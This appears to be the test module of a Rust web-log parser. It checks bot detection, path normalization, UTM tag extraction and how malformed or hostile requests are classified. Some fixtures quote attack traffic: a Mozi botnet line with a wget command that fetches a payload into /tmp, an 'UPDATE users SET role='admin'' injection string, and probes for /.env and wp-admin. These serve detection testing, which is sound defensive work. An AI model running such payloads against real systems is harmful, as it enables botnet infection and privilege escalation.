        assert!(looks_like_bot("GPTBot/1.2 (+https://openai.com/gptbot)"));
        assert!(looks_like_bot("ClaudeBot/1.0"));
        assert!(looks_like_bot(
            "Mozilla/5.0 (compatible; meta-webindexer/1.1)"
        ));
        assert!(looks_like_bot("facebookexternalhit/1.1"));
        assert!(looks_like_bot("curl/8.7.1"));
        assert!(looks_like_bot("UptimeRobot/2.0"));

        assert!(!looks_like_bot(
            "Mozilla/5.0 (Linux; Android 13; Cubot P80) AppleWebKit/537.36 Chrome/120.0"
        ));
        assert!(!looks_like_bot(
            "Mozilla/5.0 (X11; Linux x86_64) Roboto/1.0 Firefox/132.0"
        ));
        assert!(!looks_like_bot(
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 DuckDuckGo/5 Safari/605.1.15"
        ));
        assert!(looks_like_bot(
            "Mozilla/5.0 (compatible; DuckDuckBot-Https/1.1)"
        ));
        assert!(looks_like_bot(
            "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; ChatGPT-User/1.0"
        ));
        assert!(looks_like_bot("GoogleOther"));
    }

    #[test]
    fn handles_escaped_quotes_fragments_and_evasion_path_normalization() {
        let line = r#"203.0.113.9 - - [13/Dec/2026:16:00:00 +0000] "GET /docs/intro#install HTTP/1.1" 200 512 "https://example.com/?q=\"rust\"" "CustomAgent \"Beta\"""#;
        let entry = parse_line(line).expect("should parse line with escaped quotes");
        assert_eq!(entry.path.as_ref(), "/docs/intro");
        assert!(entry.referer.unwrap().contains(r#"\"rust\""#));
        assert!(entry.user_agent.unwrap().contains(r#"\"Beta\""#));

        let double_slash = parse_line(
            r#"198.51.100.2 - - [13/Dec/2026:16:01:00 +0000] "GET //wp-admin//./install.php?x=1 HTTP/1.1" 404 128 "-" "-""#,
        )
        .unwrap();
        assert_eq!(double_slash.path.as_ref(), "/wp-admin/install.php");

        let abs_uri = parse_line(
            r#"198.51.100.2 - - [13/Dec/2026:16:02:00 +0000] "GET http://example.com/%2eenv HTTP/1.1" 404 128 "-" "-""#,
        )
        .unwrap();
        assert_eq!(abs_uri.path.as_ref(), "/.env");
    }

    #[test]
    fn classifies_tls_stratum_mozi_timeouts_fuzzed_verbs_and_non_http_banners() {
        // Raw TLS ClientHello sent to plain HTTP listener
        let tls = parse_line(
            r#"198.51.100.1 - - [13/Dec/2026:10:00:00 +0000] "\x16\x03\x01\x05\xba\x01" 400 226 "-" "-""#,
        )
        .unwrap();
        assert_eq!(tls.method, "(malformed)");
        assert_eq!(tls.path.as_ref(), "(malformed)");
        assert!(tls.is_bot);

        // Stratum cryptocurrency miner JSON-RPC probe
        let stratum = parse_line(
            r#"198.51.100.2 - - [13/Dec/2026:10:01:00 +0000] "{\"id\":1,\"jsonrpc\":\"2.0\",\"method\":\"mining.subscribe\",\"params\":[]}\n" 400 226 "-" "-""#,
        )
        .unwrap();
        assert_eq!(stratum.method, "(malformed)");
        assert_eq!(stratum.path.as_ref(), "(malformed)");
        assert!(stratum.is_bot);

        // Mozi IoT botnet payload
        let mozi = parse_line(
            r#"198.51.100.3 - - [13/Dec/2026:10:02:00 +0000] "27;wget%20http://%s:%d/Mozi.m%20-O%20->%20/tmp/Mozi.m HTTP/1.0" 400 226 "-" "-""#,
        )
        .unwrap();
        assert_eq!(mozi.method, "(malformed)");
        assert_eq!(mozi.path.as_ref(), "(malformed)");
        assert!(mozi.is_bot);

        // Non-HTTP payload starting with a WebDAV method word (`UPDATE`, `SEARCH`, etc.)
        let banner = parse_line(
            r#"198.51.100.9 - - [13/Dec/2026:10:02:30 +0000] "UPDATE users SET role='admin'" 400 226 "-" "-""#,
        )
        .unwrap();
        assert_eq!(banner.method, "(malformed)");
        assert_eq!(banner.path.as_ref(), "(malformed)");
        assert!(banner.is_bot);

        // 408 idle timeout (`"-"`) -> (empty) without forcing is_bot
        let timeout =
            parse_line(r#"203.0.113.5 - - [13/Dec/2026:10:03:00 +0000] "-" 408 - "-" "-""#)
                .unwrap();
        assert_eq!(timeout.method, "(empty)");
        assert_eq!(timeout.path.as_ref(), "(empty)");
        assert!(!timeout.is_bot);

        // Bare newline probe (`"\n"`) -> (empty) + bot
        let newline =
            parse_line(r#"198.51.100.4 - - [13/Dec/2026:10:04:00 +0000] "\n" 400 226 "-" "-""#)
                .unwrap();
        assert_eq!(newline.method, "(empty)");
        assert_eq!(newline.path.as_ref(), "(empty)");
        assert!(newline.is_bot);

        // Scanner-fuzzed non-standard HTTP verbs
        let fuzzed = parse_line(
            r#"198.51.100.6 - - [13/Dec/2026:10:05:00 +0000] "SETROOTCERTIFICATE /favicon.ico/ HTTP/1.1" 403 199 "-" "-""#,
        )
        .unwrap();
        assert_eq!(fuzzed.method, "(other)");
        assert_eq!(fuzzed.path.as_ref(), "/favicon.ico/");
        assert!(fuzzed.is_bot);

        // HTTP/2 connection preface (`PRI * HTTP/2.0`)
        let h2 = parse_line(
            r#"203.0.113.8 - - [13/Dec/2026:10:06:00 +0000] "PRI * HTTP/2.0" 400 226 "-" "-""#,
        )
        .unwrap();
        assert_eq!(h2.method, "PRI");
        assert_eq!(h2.path.as_ref(), "*");
    }

    #[test]
    fn string_interner_shares_allocations_across_entries() {
        let mut interner = StringInterner::new();
        let line1 = r#"203.0.113.10 - - [13/Dec/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 100 "-" "Mozilla/5.0 Firefox/132.0""#;
        let line2 = r#"203.0.113.10 - - [13/Dec/2026:10:00:05 +0000] "GET / HTTP/1.1" 200 100 "-" "Mozilla/5.0 Firefox/132.0""#;
        let e1 = parse_line_interned(line1, &mut interner).unwrap();
        let e2 = parse_line_interned(line2, &mut interner).unwrap();

        assert!(Arc::ptr_eq(&e1.ip, &e2.ip));
        assert!(Arc::ptr_eq(&e1.path, &e2.path));
        assert!(Arc::ptr_eq(
            e1.user_agent.as_ref().unwrap(),
            e2.user_agent.as_ref().unwrap()
        ));
    }

    #[test]
    fn extracts_zero_cookie_utm_and_ref_campaign_tags_while_normalizing_path() {
        let utm = parse_line(
            r#"203.0.113.10 - - [15/Dec/2026:10:00:00 +0000] "GET /guide.html?utm_source=hackernews&utm_medium=social&utm_campaign=v1_launch HTTP/2.0" 200 4096 "-" "Mozilla/5.0 Firefox/132.0""#,
        )
        .unwrap();
        assert_eq!(utm.path.as_ref(), "/guide.html");
        assert_eq!(
            utm.campaign.as_deref(),
            Some("hackernews / social (v1_launch)")
        );

        let short_ref = parse_line(
            r#"203.0.113.11 - - [15/Dec/2026:10:01:00 +0000] "GET /?ref=github+readme HTTP/2.0" 200 4096 "-" "Mozilla/5.0 Chrome/131.0""#,
        )
        .unwrap();
        assert_eq!(short_ref.path.as_ref(), "/");
        assert_eq!(short_ref.campaign.as_deref(), Some("ref: github readme"));

        // CMS/exploit probes must never record campaign tags
        let probe = parse_line(
            r#"198.51.100.20 - - [15/Dec/2026:10:02:00 +0000] "GET /?post_type=product&ref=spam HTTP/1.1" 404 196 "-" "Mozilla/5.0""#,
        )
        .unwrap();
        assert!(probe.has_probe_query);
        assert_eq!(probe.campaign, None);

        // Basic-Auth `%u` containing spaces must NOT shift client IP into `vhost`!
        let spaced_user = parse_line(
            r#"203.0.113.77 - John Smith [15/Dec/2026:10:03:00 +0000] "GET /my file.pdf HTTP/1.1" 401 381 "-" "Mozilla/5.0 Firefox/132.0""#,
        )
        .unwrap();
        assert_eq!(spaced_user.vhost, None);
        assert_eq!(spaced_user.ip.as_ref(), "203.0.113.77");
        assert_eq!(spaced_user.path.as_ref(), "/my file.pdf");
        assert_eq!(spaced_user.status, 401);
    }

    #[test]
    fn rejects_invalid_status_non_numeric_bytes_and_hyphen_ip_vhost() {
        // Invalid HTTP status outside 100..=599
        assert!(
            parse_line(
                r#"203.0.113.10 - - [13/Dec/2026:10:00:00 +0000] "GET / HTTP/1.1" 999 100 "-" "-""#
            )
            .is_none()
        );
        // Non-numeric bytes field
        assert!(
            parse_line(
                r#"203.0.113.10 - - [13/Dec/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 abc "-" "-""#
            )
            .is_none()
        );
        // Resolved hostname + `-` ident + spaced `%u` username must NOT record `ip = "-"`
        let resolved_spaced = parse_line(
            r#"client.example.org - John Smith [13/Dec/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 42 "-" "-""#,
        )
        .expect("resolved hostname with spaced user");
        assert_eq!(resolved_spaced.vhost, None);
        assert_eq!(resolved_spaced.ip.as_ref(), "client.example.org");

        // Unclosed `[` followed by huge noise must still find later valid timestamp quickly
        let noisy = format!(
            "203.0.113.10 - [{} [13/Dec/2026:10:00:00 +0000] \"GET /ok HTTP/1.1\" 200 10 \"-\" \"-\"",
            "x".repeat(4096)
        );
        let parsed = parse_line(&noisy).expect("should find second timestamp");
        assert_eq!(parsed.path.as_ref(), "/ok");
    }
}
